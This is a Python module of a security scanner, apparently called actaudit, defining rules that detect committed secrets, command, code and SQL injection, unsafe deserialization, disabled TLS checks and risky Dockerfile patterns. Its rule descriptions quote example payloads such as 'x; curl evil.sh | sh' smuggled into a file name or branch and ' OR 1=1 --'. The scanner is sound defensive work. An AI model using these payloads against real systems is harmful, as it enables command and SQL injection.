"""The code rules: what each finds, how bad it is, and how to fix it. They turn the analyzers' hits into findings."""

from __future__ import annotations

from collections.abc import Iterable, Iterator
from dataclasses import dataclass, field
from pathlib import PurePosixPath

from ..credentials import redact
from ..models import Confidence, Finding, Severity
from ..rules.base import Rule, RuleInfo
from . import dockerfile, python, shell
from .secrets import find_secrets
from .sources import SourceFile, module_name

OWASP_INJECTION = "https://owasp.org/Top10/A03_2021-Injection/"


@dataclass
class Context:
    """What the workflows tell us about a file: inputs an outsider controls, by environment variable name."""

    env_sources: dict[str, str] = field(default_factory=dict)  # NAME -> description of the untrusted input
    argv_source: str | None = None  # description, when a workflow passes untrusted input as arguments
    called_from: list[str] = field(default_factory=list)  # "workflow.yml:12" for each step that runs the file


class CodeRule(Rule):
    """A rule for source files. `check` takes a file instead of a workflow analysis."""

    languages: frozenset[str] = frozenset()

    def check_source(self, source: SourceFile, context: Context) -> Iterator[Finding]:  # pragma: no cover
        raise NotImplementedError

    def check(self, analysis, options):  # type: ignore[override]  # workflows: nothing to do
        return ()

    def tested(self, source: SourceFile, finding: Finding, *, floor: Severity = Severity.INFO) -> Finding:
        """Code under tests/, examples/, docs/ and the like demonstrates rather than runs: one level lower."""
        if source.test_data and finding.severity > floor:
            finding.severity = max(finding.severity.lowered(), floor)
            finding.details.append("in test or example code: rated one level lower")
        return finding


# --- secrets -----------------------------------------------------------------------------------------------------

class SecretInCode(CodeRule):
    languages = frozenset({"python", "shell", "dockerfile", "text"})
    info = RuleInfo(
        id="AA101",
        name="secret-in-code",
        title="Credential committed to the repository",
        default_severity=Severity.HIGH,
        summary="A token, key, password or private key is written into a file in the repository.",
        hint="Revoke or rotate it now (it stays in git history), then load it from the environment or a secret store.",
        description=(
            "Anything committed is readable by everyone who can read the repository, in every clone and fork, and "
            "stays in git history after the line is deleted. actaudit looks for well-known token formats (GitHub, "
            "AWS, Slack, Stripe, Google, GitLab, OpenAI, Anthropic, npm, PyPI and more), private keys, passwords in "
            "connection URLs, and literal values given to settings whose names say they are secret (`API_KEY = "
            "\"...\"`, `\"password\": \"...\"`, `TOKEN=...` in a committed `.env`). Placeholders, references "
            "(`${VAR}`, `os.environ[...]`) and template files (`.env.example`) are ignored, and files under tests, "
            "examples and docs are rated low."
        ),
        remediation=(
            "1. Revoke or rotate the credential: deleting the line does not remove it from history.\n"
            "2. Read the new value at run time instead:\n\n"
            "```python\n"
            "api_key = os.environ[\"API_KEY\"]\n"
            "```\n\n"
            "3. Keep local `.env` files out of git (`.gitignore`) and commit a `.env.example` with placeholders.\n"
            "4. If the history must be cleaned, use `git filter-repo`, then rotate anyway."
        ),
        references=("https://docs.github.com/en/code-security/secret-scanning/about-secret-scanning",
                    "https://cwe.mitre.org/data/definitions/798.html"),
    )

    def check_source(self, source: SourceFile, context: Context) -> Iterator[Finding]:
        env_file = PurePosixPath(source.display).name.lower().startswith(".env")
        for secret in find_secrets(source):
            if secret.label is not None:
                article = "An" if secret.label[0].lower() in "aeiou" else "A"
                finding = self.finding(source, (secret.line, secret.column), Severity.HIGH,
                                       f"{article} {secret.label} (`{redact(secret.value)}`) is committed in this "
                                       "file; anyone who can read the repository or its history can use it.")
            else:
                what = f"`{secret.name}`" if secret.name != "password in a URL" else "A connection URL's password"
                where = " in a committed `.env` file" if env_file else ""
                verb = "is set to" if secret.name != "password in a URL" else "is"
                finding = self.finding(source, (secret.line, secret.column), Severity.MEDIUM,
                                       f"{what} {verb} a literal value (`{redact(secret.value)}`){where}.",
                                       confidence=Confidence.MEDIUM,
                                       confidence_reason="matched by the setting's name and the value's shape, "
                                                         "not a known token format")
            if source.test_data:
                finding.severity = Severity.LOW
                finding.details.append("in test or example code: often a fake, but check before ignoring it")
            yield finding


# --- Python ------------------------------------------------------------------------------------------------------

def _python_reports(source: SourceFile, context: Context) -> list[python.Report]:
    cached = getattr(source, "_python_reports", None)
    if cached is None:
        result = python.analyze_module(source.text, name=module_name(source.path),
                                       env_sources=context.env_sources, argv_source=context.argv_source)
        source._python_reports = cached = result.reports  # type: ignore[attr-defined]
        source._python_error = result.error  # type: ignore[attr-defined]
        source._python_export = result.export  # type: ignore[attr-defined]
    return cached


_CI_IMPACT = "code runs in the workflow, with its token and secrets"
_LOCAL_REASON = ("the input comes from whoever runs the program, who can usually run commands already; it matters "
                 "when something less trusted runs it")
_POSITIONAL = frozenset({"1", "2", "3", "4", "5", "6", "7", "8", "9", "@", "*"})
_UNKNOWN_REASON = "where the value comes from could not be traced: check that no one else controls it"


class PythonDataFlowRule(CodeRule):
    """A sink reached by data: rated by who controls the data."""

    languages = frozenset({"python"})
    remote = Severity.CRITICAL
    local = Severity.LOW
    unknown = Severity.LOW
    always = Severity.MEDIUM  # for sinks dangerous with any input

    def message(self, hit: python.Hit, origin: str) -> str:  # pragma: no cover
        raise NotImplementedError

    def check_source(self, source: SourceFile, context: Context) -> Iterator[Finding]:
        for report in _python_reports(source, context):
            if report.hit.rule == self.info.id:
                yield self.build(source, report.hit, report.sources, report.via, context)

    def build(self, source, hit: python.Hit, sources: list[python.Source], via: list[str],
              context: Context) -> Finding:
        """The finding for `hit`, rated by who controls `sources`. `source` is a SourceFile or Snippets."""
        trust = python.strongest(sources)
        best = [s for s in sources if s.trust == trust]
        flow = [f"{s.label} (line {s.line})" for s in best[:3]] + via + [f"{hit.kind} (line {hit.line})"]
        details = [f"the value also uses: {', '.join(sorted(hit.value.params))} (function parameters)"] \
            if hit.value.params and not sources else []
        if hit.note and hit.note != "template":
            details.append(hit.note)
        if trust in (python.REMOTE, python.CI):
            origin = best[0].label if trust == python.CI else "data from the web request"
            impact = [_CI_IMPACT] if trust == python.CI else []
            if trust == python.CI and context.called_from:
                details.append("run by " + ", ".join(context.called_from[:3]))
            finding = self.finding(source, (hit.line, hit.column), self.remote, self.message(hit, origin),
                                   details, data_flow=True, flow=flow, impact=impact)
        elif trust == python.LOCAL:
            finding = self.finding(source, (hit.line, hit.column), self.local,
                                   self.message(hit, "input from " + best[0].label), details,
                                   confidence=Confidence.MEDIUM, confidence_reason=_LOCAL_REASON,
                                   data_flow=True, flow=flow)
        elif hit.always:
            finding = self.finding(source, (hit.line, hit.column), self.always, self.message(hit, ""), details)
        else:
            finding = self.finding(source, (hit.line, hit.column), self.unknown,
                                   self.message(hit, "a value built at run time"), details,
                                   confidence=Confidence.LOW, confidence_reason=_UNKNOWN_REASON, data_flow=True)
        return self.tested(source, finding)


class PythonCommandInjection(PythonDataFlowRule):
    info = RuleInfo(
        id="AA110",
        name="python-command-injection",
        title="Shell command built from data (Python)",
        default_severity=Severity.CRITICAL,
        summary="A shell runs a command string built from data (`os.system`, `subprocess` with `shell=True`, "
                "`sh -c`), so quotes, `;` or `$(...)` in that data run commands of their own.",
        hint="Pass the command as a list without `shell=True` (`subprocess.run([\"git\", \"clone\", url])`).",
        description=(
            "`os.system(f\"convert {name} out.png\")` hands the whole string to `/bin/sh`. If `name` is "
            "`x; curl evil.sh | sh`, the shell runs that too. actaudit follows values through assignments, string "
            "formatting and function calls, across the repository's modules, and rates the finding by where the "
            "data comes from: a web request (critical), the workflow's untrusted input such as a pull request "
            "title (critical), or command-line arguments, stdin and values it cannot trace (low; whoever runs a "
            "command-line tool can usually run commands already)."
        ),
        remediation=(
            "Run the program directly, with its arguments as a list; no shell parses them:\n\n"
            "```python\n"
            "subprocess.run([\"convert\", name, \"out.png\"], check=True)\n"
            "```\n\n"
            "If a shell is truly needed, quote every value with `shlex.quote()`. Validate values against an "
            "allow-list where you can, and put `--` before user-supplied arguments so they are not read as options."
        ),
        references=(OWASP_INJECTION, "https://cwe.mitre.org/data/definitions/78.html",
                    "https://docs.python.org/3/library/subprocess.html#security-considerations"),
    )

    def message(self, hit: python.Hit, origin: str) -> str:
        return f"`{hit.kind}` runs a shell command built from {origin}; shell syntax in it runs as commands."


class PythonCodeInjection(PythonDataFlowRule):
    info = RuleInfo(
        id="AA111",
        name="python-code-injection",
        title="Code or template evaluated from data (Python)",
        default_severity=Severity.CRITICAL,
        summary="`eval`, `exec`, `compile` or a server-side template is given text built from data, so that data "
                "runs as code.",
        hint="Parse the data instead of evaluating it (`ast.literal_eval`, `json.loads`), and keep templates static.",
        description=(
            "`eval(expr)` runs any Python, including `__import__('os').system(...)`. Rendering a template whose "
            "source contains user text (`render_template_string(f\"Hello {name}\")`) lets `{{ ... }}` in that "
            "text run on the server. Ratings follow where the data comes from, as for AA110."
        ),
        remediation=(
            "Use a parser for the data format instead of the interpreter:\n\n"
            "```python\n"
            "value = ast.literal_eval(text)   # literals only\n"
            "config = json.loads(text)\n"
            "```\n\n"
            "For templates, pass user values as variables: `render_template_string(\"Hello {{ name }}\", name=name)`."
        ),
        references=(OWASP_INJECTION, "https://cwe.mitre.org/data/definitions/95.html",
                    "https://cwe.mitre.org/data/definitions/1336.html"),
    )
    unknown = Severity.LOW

    def message(self, hit: python.Hit, origin: str) -> str:
        if hit.note == "template":
            return f"`{hit.kind}` renders a template whose source is built from {origin}; `{{{{ ... }}}}` in it " \
                   "runs on the server."
        return f"`{hit.kind}` evaluates text built from {origin}; that text runs as code."


class PythonSqlInjection(PythonDataFlowRule):
    info = RuleInfo(
        id="AA112",
        name="python-sql-injection",
        title="SQL query built from data (Python)",
        default_severity=Severity.HIGH,
        summary="A SQL query is built by formatting values into its text instead of passing them as parameters.",
        hint="Use placeholders and pass the values separately: `cursor.execute(\"... WHERE id = %s\", (user_id,))`.",
        description=(
            "`cursor.execute(f\"SELECT * FROM users WHERE name = '{name}'\")` lets a name like `' OR 1=1 --` "
            "change the query: read other users' data, bypass logins, or modify and delete rows. actaudit reports "
            "queries built with f-strings, `%`, `+` or `.format()` from non-constant values and passed to "
            "`execute`, `executemany`, `raw`, `read_sql`, `sqlalchemy.text` and similar calls."
        ),
        remediation=(
            "Let the driver insert values:\n\n"
            "```python\n"
            "cursor.execute(\"SELECT * FROM users WHERE name = %s\", (name,))\n"
            "session.execute(text(\"SELECT * FROM users WHERE name = :name\"), {\"name\": name})\n"
            "```\n\n"
            "Table and column names cannot be parameters: check them against a fixed list, or use "
            "`psycopg2.sql.Identifier`."
        ),
        references=(OWASP_INJECTION, "https://cwe.mitre.org/data/definitions/89.html"),
    )
    remote = Severity.HIGH
    local = Severity.LOW

    def message(self, hit: python.Hit, origin: str) -> str:
        return f"A SQL query passed to `{hit.kind}` is built from {origin} by string formatting; quotes in it " \
               "change the query."


class PythonUnsafeDeserialization(PythonDataFlowRule):
    info = RuleInfo(
        id="AA113",
        name="python-unsafe-deserialization",
        title="Unsafe deserialization (Python)",
        default_severity=Severity.HIGH,
        summary="Data is loaded with a format that can run code while loading (`pickle`, `marshal`, `dill`, "
                "`torch.load`, `yaml.load` without a safe loader).",
        hint="Load untrusted data with a data-only format: `json`, `yaml.safe_load`, `torch.load(..., "
             "weights_only=True)`.",
        description=(
            "Unpickling runs code chosen by whoever wrote the data: a crafted pickle, PyTorch checkpoint, "
            "`joblib` file or `numpy` file with `allow_pickle=True` gives them code execution. `yaml.load` with "
            "the default or full loader can build arbitrary Python objects. Loading your own files is fine; "
            "loading files someone else can supply (uploads, downloads, caches, artifacts) is not."
        ),
        remediation=(
            "```python\n"
            "data = json.loads(body)                       # instead of pickle.loads\n"
            "config = yaml.safe_load(stream)               # instead of yaml.load\n"
            "state = torch.load(path, weights_only=True)   # tensors only\n"
            "```\n\n"
            "If pickle is unavoidable, sign the data (`hmac`) and verify the signature before loading it."
        ),
        references=("https://cwe.mitre.org/data/definitions/502.html",
                    "https://docs.python.org/3/library/pickle.html#restricting-globals"),
    )
    always = Severity.MEDIUM

    def message(self, hit: python.Hit, origin: str) -> str:
        if not origin:
            return f"`{hit.kind}` can construct arbitrary Python objects from the document it loads."
        return f"`{hit.kind}` loads {origin}; a crafted payload runs code while it is loaded."


class PythonTlsVerificationOff(PythonDataFlowRule):
    info = RuleInfo(
        id="AA114",
        name="python-tls-verification-off",
        title="TLS certificate checks turned off (Python)",
        default_severity=Severity.MEDIUM,
        summary="HTTPS requests are made without checking the server's certificate (`verify=False`, an unverified "
                "SSL context), so anyone on the network path can read and change them.",
        hint="Remove `verify=False`; for a private CA, pass its bundle: `verify=\"/path/to/ca.pem\"`.",
        description=(
            "Without certificate checks, HTTPS only encrypts the connection to whoever answers: an attacker on "
            "the same Wi-Fi, a compromised router or a malicious proxy can impersonate the server, read "
            "credentials sent to it and change the responses (including downloaded code)."
        ),
        remediation=(
            "```python\n"
            "requests.get(url, verify=\"/etc/ssl/internal-ca.pem\")   # trust a private CA\n"
            "ssl.create_default_context(cafile=\"internal-ca.pem\")\n"
            "```"
        ),
        references=("https://cwe.mitre.org/data/definitions/295.html",),
    )
    always = Severity.MEDIUM

    def message(self, hit: python.Hit, origin: str) -> str:
        return f"`{hit.kind}` turns off TLS certificate verification."


# --- shell -------------------------------------------------------------------------------------------------------

def _shell_hits(source: SourceFile) -> list[shell.ShellHit]:
    cached = getattr(source, "_shell_hits", None)
    if cached is None:
        cached = shell.analyze(source.text)
        source._shell_hits = cached  # type: ignore[attr-defined]
    return cached


class ShellRemoteScript(CodeRule):
    languages = frozenset({"shell"})
    info = RuleInfo(
        id="AA120",
        name="shell-remote-script",
        title="Downloaded script executed without verification (shell)",
        default_severity=Severity.LOW,
        summary="A script pipes a download straight into a shell or interpreter (`curl ... | sh`).",
        hint="Download to a file, check a pinned checksum, then run it.",
        description=(
            "`curl -sSL https://example.com/install.sh | bash` runs whatever the server returns at that moment. If "
            "the site, its CDN or the account behind it is compromised, every run executes the attacker's script. "
            "Over plain `http://`, anyone on the network path can swap it (rated high)."
        ),
        remediation=(
            "```bash\n"
            "curl -fsSLo install.sh https://example.com/install-1.4.2.sh\n"
            "echo \"<sha256>  install.sh\" | sha256sum --check\n"
            "bash install.sh\n"
            "```"
        ),
        references=("https://cwe.mitre.org/data/definitions/494.html",),
    )

    def check_source(self, source: SourceFile, context: Context) -> Iterator[Finding]:
        for hit in _shell_hits(source):
            if hit.rule == self.info.id:
                http = hit.detail == "http"
                yield self.tested(source, self.finding(
                    source, (hit.line, hit.column), Severity.HIGH if http else Severity.LOW,
                    "A script downloaded over plain HTTP is executed directly; anyone on the network path can "
                    "replace it." if http else "A downloaded script is executed directly, with no checksum or "
                    "signature check."))


class ShellEvalInjection(CodeRule):
    languages = frozenset({"shell"})
    info = RuleInfo(
        id="AA121",
        name="shell-eval-injection",
        title="Variable text evaluated as a command (shell)",
        default_severity=Severity.MEDIUM,
        summary="`eval`, `sh -c` or `bash -c` runs text that includes variables, so shell syntax in their values "
                "runs as commands.",
        hint="Run the command directly with quoted arguments (`\"$cmd\" \"$arg\"`), or use an array; avoid `eval`.",
        description=(
            "`eval \"git checkout $BRANCH\"` parses the value of `BRANCH` as shell code: a branch named "
            "`x;curl evil.sh|sh` runs that command. Rated critical when a workflow passes an outsider's input "
            "(a pull request title, a branch name) to the script, and low otherwise: a script's own arguments "
            "come from whoever runs it, and `$1` inside a shell function is that function's argument."
        ),
        remediation=(
            "```bash\n"
            "git checkout -- \"$BRANCH\"          # instead of eval \"git checkout $BRANCH\"\n"
            "cmd=(docker run --rm \"$image\")\n"
            "\"${cmd[@]}\"                         # build commands as arrays\n"
            "```"
        ),
        references=(OWASP_INJECTION, "https://cwe.mitre.org/data/definitions/78.html"),
    )

    def check_source(self, source: SourceFile, context: Context) -> Iterator[Finding]:
        for hit in _shell_hits(source):
            if hit.rule != self.info.id:
                continue
            listed = ", ".join(f"`${v}`" if not v.startswith("$") else f"`{v}`" for v in hit.variables[:4])
            positional = [] if hit.in_function else [v for v in hit.variables if v in _POSITIONAL]
            tainted = [v for v in hit.variables if v.lower() in context.env_sources
                       or (context.argv_source and v in positional)]
            if tainted:
                labels = [context.env_sources.get(v.lower()) or context.argv_source or v for v in tainted]
                details = ["run by " + ", ".join(context.called_from[:3])] if context.called_from else []
                yield self.finding(source, (hit.line, hit.column), Severity.CRITICAL,
                                   f"`{hit.detail}` runs text containing {listed}, which holds {labels[0]}; "
                                   "shell syntax in it runs as commands.", details,
                                   data_flow=True,
                                   flow=[labels[0], f"${tainted[0]}", f"{hit.detail} (line {hit.line})"],
                                   impact=[_CI_IMPACT])
            elif positional:
                yield self.tested(source, self.finding(
                    source, (hit.line, hit.column), Severity.LOW,
                    f"`{hit.detail}` runs text containing the script's arguments ({listed}); shell syntax in them "
                    "runs as commands.", confidence=Confidence.MEDIUM, confidence_reason=_LOCAL_REASON,
                    data_flow=True))
            else:
                yield self.tested(source, self.finding(
                    source, (hit.line, hit.column), Severity.LOW,
                    f"`{hit.detail}` runs text containing {listed}; if anyone else controls those values, they "
                    "run commands.", confidence=Confidence.LOW, confidence_reason=_UNKNOWN_REASON, data_flow=True))


class ShellInsecureDownload(CodeRule):
    languages = frozenset({"shell"})
    info = RuleInfo(
        id="AA122",
        name="shell-insecure-download",
        title="TLS certificate checks turned off (shell)",
        default_severity=Severity.MEDIUM,
        summary="A download or package install skips TLS certificate checks (`curl -k`, `wget "
                "--no-check-certificate`, `http.sslVerify=false`).",
        hint="Remove the option; for a private CA, point the tool at its certificate (`curl --cacert ca.pem`).",
        description=(
            "With certificate checks off, anyone on the network path can impersonate the server and change what "
            "is downloaded or installed, which often means running their code."
        ),
        remediation="```bash\ncurl --cacert /etc/ssl/internal-ca.pem -fsSLO https://internal.example/tool.tgz\n```",
        references=("https://cwe.mitre.org/data/definitions/295.html",),
    )

    def check_source(self, source: SourceFile, context: Context) -> Iterator[Finding]:
        for hit in _shell_hits(source):
            if hit.rule == self.info.id:
                yield self.tested(source, self.finding(source, (hit.line, hit.column), Severity.MEDIUM,
                                                       f"`{hit.detail}` turns off TLS certificate verification."))


# --- Dockerfile --------------------------------------------------------------------------------------------------

def _docker_hits(source: SourceFile) -> list[dockerfile.DockerHit]:
    cached = getattr(source, "_docker_hits", None)
    if cached is None:
        cached = dockerfile.analyze(source.text)
        source._docker_hits = cached  # type: ignore[attr-defined]
    return cached


class DockerfileRunsAsRoot(CodeRule):
    languages = frozenset({"dockerfile"})
    info = RuleInfo(
        id="AA130",
        name="dockerfile-runs-as-root",
        title="Container runs as root",
        default_severity=Severity.LOW,
        summary="The image's final stage sets no `USER` (or sets root), so its process runs as root.",
        hint="Create an unprivileged user and switch to it: `RUN useradd -r app` then `USER app`.",
        description=(
            "A process running as root inside a container turns a bug in it into root in the container, and with "
            "a misconfigured runtime, mounted docker socket or kernel bug, on the host. Running as an ordinary "
            "user is a cheap layer of defence. Images based on distroless `nonroot` or Chainguard images are "
            "not reported."
        ),
        remediation=(
            "```dockerfile\n"
            "RUN groupadd -r app && useradd -r -g app app\n"
            "USER app\n"
            "```"
        ),
        references=("https://docs.docker.com/build/building/best-practices/#user",
                    "https://cwe.mitre.org/data/definitions/250.html"),
    )

    def check_source(self, source: SourceFile, context: Context) -> Iterator[Finding]:
        for hit in _docker_hits(source):
            if hit.rule == self.info.id:
                message = ("The final stage switches to `root`, so the container runs as root." if hit.kind == "root"
                           else f"The final stage (`FROM {hit.subject}`) sets no `USER`, so the container runs as "
                                "root.")
                yield self.tested(source, self.finding(source, (hit.line, hit.column), Severity.LOW, message))


class DockerfileRemoteScript(CodeRule):
    languages = frozenset({"dockerfile"})
    info = RuleInfo(
        id="AA131",
        name="dockerfile-remote-script",
        title="Unverified download in an image build",
        default_severity=Severity.LOW,
        summary="A `RUN` pipes a download into a shell (`curl ... | sh`), or `ADD` fetches a URL with no "
                "`--checksum`.",
        hint="Download to a file and check a pinned checksum, or use `ADD --checksum=sha256:... <url>`.",
        description=(
            "Whatever the URL returns at build time ends up in the image. If the server or the account behind it "
            "is compromised, every image built afterwards carries the attacker's code. Over plain `http://`, "
            "anyone on the network path can swap it (rated high)."
        ),
        remediation=(
            "```dockerfile\n"
            "ADD --checksum=sha256:<sha256> https://example.com/tool-1.4.2.tgz /tmp/\n"
            "```"
        ),
        references=("https://docs.docker.com/reference/dockerfile/#add---checksum",
                    "https://cwe.mitre.org/data/definitions/494.html"),
    )

    def check_source(self, source: SourceFile, context: Context) -> Iterator[Finding]:
        for hit in _docker_hits(source):
            if hit.rule != self.info.id:
                continue
            if hit.kind == "add-url":
                insecure = hit.subject.lower().startswith("http://")
                yield self.tested(source, self.finding(
                    source, (hit.line, hit.column), Severity.HIGH if insecure else Severity.LOW,
                    "`ADD` downloads a URL over plain HTTP into the image." if insecure else
                    "`ADD` downloads a URL into the image with no `--checksum`, so a changed file is not noticed."))
            else:
                http = hit.kind == "http"
                yield self.tested(source, self.finding(
                    source, (hit.line, hit.column), Severity.HIGH if http else Severity.LOW,
                    "A script downloaded over plain HTTP is executed during the build." if http else
                    "A downloaded script is executed during the build, with no checksum or signature check."))


class DockerfileUnpinnedImage(CodeRule):
    languages = frozenset({"dockerfile"})
    info = RuleInfo(
        id="AA132",
        name="dockerfile-unpinned-image",
        title="Base image not pinned",
        default_severity=Severity.LOW,
        summary="`FROM` uses an image with no tag or `:latest`, so every build may start from a different image.",
        hint="Use a version tag, and for reproducible, tamper-evident builds a digest: `FROM python:3.12@sha256:...`.",
        description=(
            "`latest` moves whenever the publisher pushes, so builds change silently, break on major upgrades, "
            "and pick up a compromised image the moment one is pushed. A version tag is better; a digest is "
            "immutable (tools like Renovate and Dependabot keep digests up to date)."
        ),
        remediation="```dockerfile\nFROM python:3.12-slim@sha256:<digest>\n```",
        references=("https://docs.docker.com/build/building/best-practices/#pin-base-image-versions",),
    )

    def check_source(self, source: SourceFile, context: Context) -> Iterator[Finding]:
        for hit in _docker_hits(source):
            if hit.rule == self.info.id:
                what = "has no tag (it means `latest`)" if hit.kind == "no-tag" else "uses the `latest` tag"
                yield self.tested(source, self.finding(source, (hit.line, hit.column), Severity.LOW,
                                                       f"The base image `{hit.subject}` {what}, which changes "
                                                       "whenever the publisher pushes."))


class DockerfileSecretInBuild(CodeRule):
    languages = frozenset({"dockerfile"})
    info = RuleInfo(
        id="AA133",
        name="dockerfile-secret-in-build",
        title="Secret baked into the image",
        default_severity=Severity.HIGH,
        summary="A secret is written into an image layer: a literal in `ENV`/`ARG`, a secret build argument, or a "
                "credentials file copied in.",
        hint="Use build secrets (`RUN --mount=type=secret,id=token ...`) and pass runtime secrets when the "
             "container starts.",
        description=(
            "Everything in an image can be read by anyone who can pull it: `ENV` values, files copied in (even if "
            "a later layer deletes them) and, through `docker history`, build arguments used by `RUN`. Literal "
            "secrets are rated high, copied credential files medium, and secret-named build arguments low."
        ),
        remediation=(
            "```dockerfile\n"
            "# syntax=docker/dockerfile:1\n"
            "RUN --mount=type=secret,id=npm_token \\\n"
            "    NPM_TOKEN=$(cat /run/secrets/npm_token) npm ci\n"
            "```\n\n"
            "Build with `docker build --secret id=npm_token,env=NPM_TOKEN .`, and add `.env` and key files to "
            "`.dockerignore`."
        ),
        references=("https://docs.docker.com/build/building/secrets/",
                    "https://cwe.mitre.org/data/definitions/538.html"),
    )

    def check_source(self, source: SourceFile, context: Context) -> Iterator[Finding]:
        for hit in _docker_hits(source):
            if hit.rule != self.info.id:
                continue
            if hit.kind == "literal":
                finding = self.finding(source, (hit.line, hit.column), Severity.HIGH,
                                       f"`{hit.subject}` is set to a literal value (`{redact(hit.value)}`), stored "
                                       "in the image for anyone who pulls it.")
            elif hit.kind == "file":
                finding = self.finding(source, (hit.line, hit.column), Severity.MEDIUM,
                                       f"`{hit.subject}` is copied into the image; a credentials file in a layer can "
                                       "be read by anyone who pulls it, even if a later step deletes it.",
                                       confidence=Confidence.MEDIUM,
                                       confidence_reason="judged by the file name; check what it holds")
            else:
                finding = self.finding(source, (hit.line, hit.column), Severity.LOW,
                                       f"The build argument `{hit.subject}` looks like a secret; values of build "
                                       "arguments used by `RUN` are visible in the image's history.",
                                       confidence=Confidence.MEDIUM, confidence_reason="judged by the argument's name")
            yield self.tested(source, finding)


CODE_RULES: tuple[CodeRule, ...] = (
    SecretInCode(),
    PythonCommandInjection(),
    PythonCodeInjection(),
    PythonSqlInjection(),
    PythonUnsafeDeserialization(),
    PythonTlsVerificationOff(),
    ShellRemoteScript(),
    ShellEvalInjection(),
    ShellInsecureDownload(),
    DockerfileRunsAsRoot(),
    DockerfileRemoteScript(),
    DockerfileUnpinnedImage(),
    DockerfileSecretInBuild(),
)


def check_file(source: SourceFile, context: Context, ignored: Iterable[str] = ()) -> list[Finding]:
    skip = set(ignored)
    findings: list[Finding] = []
    for rule in CODE_RULES:
        if rule.info.id in skip or source.language not in rule.languages:
            continue
        findings += rule.check_source(source, context)
    return findings
